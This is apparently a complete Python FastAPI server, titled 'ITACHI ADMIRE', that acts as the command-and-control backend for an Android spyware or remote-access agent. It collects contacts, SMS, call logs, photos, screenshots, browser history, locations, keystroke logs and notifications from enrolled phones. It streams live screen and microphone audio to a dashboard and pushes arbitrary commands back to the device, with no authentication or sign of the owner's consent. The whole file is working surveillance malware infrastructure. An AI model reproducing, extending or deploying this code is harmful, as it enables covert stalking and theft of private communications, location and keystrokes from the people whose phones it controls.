import json
import os
import time
from typing import Any

from fastapi import FastAPI, Request, WebSocket, WebSocketDisconnect
from fastapi.responses import FileResponse, JSONResponse

app = FastAPI(title="ITACHI ADMIRE")

ONLINE_TIMEOUT_MS = 20_000

devices: dict[str, dict[str, Any]] = {}
data: dict[str, dict[str, list[Any]]] = {}
pending_commands: dict[str, list[dict[str, Any]]] = {}
pairing_codes: dict[str, dict[str, Any]] = {}
agents: dict[str, WebSocket] = {}
viewers: dict[str, set[WebSocket]] = {}

KINDS = {
    "contacts",
    "messages",
    "calls",
    "gallery_photo",
    "gallery_screenshot",
    "usage",
    "files",
    "wifi",
    "browser",
    "locations",
    "apps",
    "keylog",
    "sim_alert",
    "notifications",
}


def now_ms() -> int:
    return int(time.time() * 1000)


def blank_data() -> dict[str, list[Any]]:
    return {k: [] for k in KINDS}


def blank_state(device_id: str = "device-01") -> dict[str, Any]:
    return {
        "id": device_id,
        "device_name": device_id,
        "status": "offline",
        "last_seen": None,
    }


def compute_status(st: dict[str, Any]) -> str:
    last = st.get("last_seen")
    if not last or (now_ms() - last) > ONLINE_TIMEOUT_MS:
        return "offline"
    return "online"


async def broadcast(device_id: str, msg: dict[str, Any]) -> None:
    raw = json.dumps(msg)
    for ws in list(viewers.get(device_id, set())):
        try:
            await ws.send_text(raw)
        except Exception:
            viewers.get(device_id, set()).discard(ws)


async def queue_or_send_command(device_id: str, cmd_type: str | None, payload: dict[str, Any]) -> dict[str, Any]:
    cmd = {
        "type": "command",
        "id": os.urandom(8).hex(),
        "command": cmd_type,
        "payload": payload or {},
    }
    ws = agents.get(device_id)
    if ws:
        try:
            await ws.send_text(json.dumps(cmd))
            return {"command_id": cmd["id"], "status": "sent"}
        except Exception:
            pass
    pending_commands.setdefault(device_id, []).append(cmd)
    return {"command_id": cmd["id"], "status": "pending"}


async def flush_pending_commands(device_id: str, ws: WebSocket) -> None:
    queue = pending_commands.pop(device_id, [])
    for cmd in queue:
        try:
            await ws.send_text(json.dumps(cmd))
        except Exception:
            pending_commands.setdefault(device_id, []).insert(0, cmd)
            break


async def ingest_agent_message(device_id: str, msg: dict[str, Any]) -> None:
    devices.setdefault(device_id, blank_state(device_id))
    data.setdefault(device_id, blank_data())

    t = msg.get("type")
    st = devices[device_id]
    st["last_seen"] = now_ms()
    st["status"] = "online"

    if t == "heartbeat":
        for k in (
            "model",
            "device_name",
            "android_ver",
            "sim1",
            "sim2",
            "network",
            "battery",
            "battery_status",
            "battery_capacity",
            "avatar_url",
        ):
            if k in msg:
                st[k] = msg[k]
        if not st.get("device_name") and st.get("model"):
            st["device_name"] = st["model"]
        await broadcast(device_id, {"type": "state", "state": st})

    elif t == "frame":
        await broadcast(
            device_id,
            {
                "type": "frame",
                "stream": msg.get("stream", "screen"),
                "jpeg_b64": msg.get("jpeg_b64", ""),
                "seq": msg.get("seq", 0),
            },
        )

    elif t == "audio":
        await broadcast(
            device_id,
            {
                "type": "audio",
                "pcm_b64": msg.get("pcm_b64", ""),
                "sample_rate": msg.get("sample_rate", 16000),
                "seq": msg.get("seq", 0),
            },
        )

    elif t == "data":
        kind = msg.get("kind")
        if kind in data.get(device_id, {}):
            bucket = data[device_id][kind]
            for item in msg.get("items", []):
                bucket.insert(0, {**item, "_ts": now_ms()})
            data[device_id][kind] = bucket[:500]
            await broadcast(
                device_id,
                {"type": "data", "kind": kind, "items": msg.get("items", [])},
            )


@app.get("/health")
async def health():
    return {"ok": True, "app": "ITACHI ADMIRE"}


@app.post("/api/register-code")
async def register_code(request: Request):
    try:
        body = await request.json()
    except Exception:
        body = {}
    device_id = str(body.get("deviceId") or body.get("device_id") or "device-01").strip() or "device-01"
    code = str(body.get("code") or "").strip()
    if code:
        pairing_codes[device_id] = {"code": code, "ts": body.get("ts") or now_ms()}
    devices.setdefault(device_id, blank_state(device_id))
    data.setdefault(device_id, blank_data())
    return JSONResponse({"ok": True, "deviceId": device_id, "code": code})


@app.post("/api/devices/{device_id}/telemetry")
async def post_telemetry(device_id: str, request: Request):
    try:
        msg = await request.json()
    except Exception:
        msg = {}
    if isinstance(msg, dict) and msg:
        await ingest_agent_message(device_id, msg)
    return JSONResponse({"ok": True})


@app.get("/api/devices/{device_id}/poll")
async def poll_commands(device_id: str):
    devices.setdefault(device_id, blank_state(device_id))
    devices[device_id]["last_seen"] = now_ms()
    devices[device_id]["status"] = "online"
    cmds = pending_commands.pop(device_id, [])
    return JSONResponse({"commands": cmds})


@app.get("/api/devices")
async def list_devices():
    out = []
    for did, st in devices.items():
        current_st = {**st, "status": compute_status(st)}
        out.append({"id": did, "device_uid": did, **current_st})
    out.sort(key=lambda d: d.get("last_seen") or 0, reverse=True)
    return out


@app.get("/api/devices/{device_id}/state")
async def get_device_state(device_id: str):
    st = devices.get(device_id, blank_state(device_id))
    return {**st, "status": compute_status(st)}


@app.get("/api/devices/{device_id}/{kind}")
async def get_data(device_id: str, kind: str, request: Request = None):
    if kind == "battery":
        st = devices.get(device_id, {})
        return {
            "level": st.get("battery", 0),
            "capacity": st.get("battery_capacity"),
            "charging": st.get("battery_status") == "Charging",
            "status": st.get("battery_status") or "—",
        }
    if kind == "sim":
        st = devices.get(device_id, {})
        return {
            "sim1": st.get("sim1"),
            "sim2": st.get("sim2"),
            "network": st.get("network"),
        }
    if kind == "gallery":
        sub = request.query_params.get("kind", "photo") if request else "photo"
        return data.get(device_id, blank_data()).get(f"gallery_{sub}", [])
    return data.get(device_id, blank_data()).get(kind, [])


@app.post("/api/devices/{device_id}/command")
async def send_command(device_id: str, request: Request):
    body = await request.json()
    res = await queue_or_send_command(device_id, body.get("type"), body.get("payload", {}))
    return JSONResponse(res)


@app.websocket("/ws/agent")
async def ws_agent(ws: WebSocket, device_id: str = "device-01"):
    await ws.accept()
    devices.setdefault(device_id, blank_state(device_id))
    devices[device_id]["status"] = "online"
    devices[device_id]["last_seen"] = now_ms()
    data.setdefault(device_id, blank_data())
    agents[device_id] = ws

    await broadcast(device_id, {"type": "state", "state": {**devices[device_id], "status": "online"}})
    await flush_pending_commands(device_id, ws)

    try:
        while True:
            raw = await ws.receive_text()
            try:
                msg = json.loads(raw)
            except Exception:
                continue
            if isinstance(msg, dict):
                await ingest_agent_message(device_id, msg)

    except WebSocketDisconnect:
        pass
    finally:
        if agents.get(device_id) is ws:
            agents.pop(device_id, None)
        if device_id in devices:
            devices[device_id]["status"] = "offline"
            await broadcast(device_id, {"type": "state", "state": {**devices[device_id], "status": "offline"}})


@app.websocket("/ws/dashboard")
async def ws_dashboard(ws: WebSocket, device_id: str = "device-01"):
    await ws.accept()
    viewers.setdefault(device_id, set()).add(ws)
    try:
        st = {**devices.get(device_id, blank_state(device_id))}
        st["status"] = compute_status(st)
        await ws.send_text(
            json.dumps(
                {
                    "type": "snapshot",
                    "state": st,
                    "data": data.get(device_id, blank_data()),
                }
            )
        )
        while True:
            raw = await ws.receive_text()
            try:
                msg = json.loads(raw)
            except Exception:
                continue
            if msg.get("type") == "command":
                await queue_or_send_command(device_id, msg.get("command"), msg.get("payload", {}))
    except WebSocketDisconnect:
        pass
    finally:
        viewers.get(device_id, set()).discard(ws)


@app.get("/")
async def index():
    return FileResponse("index.html")
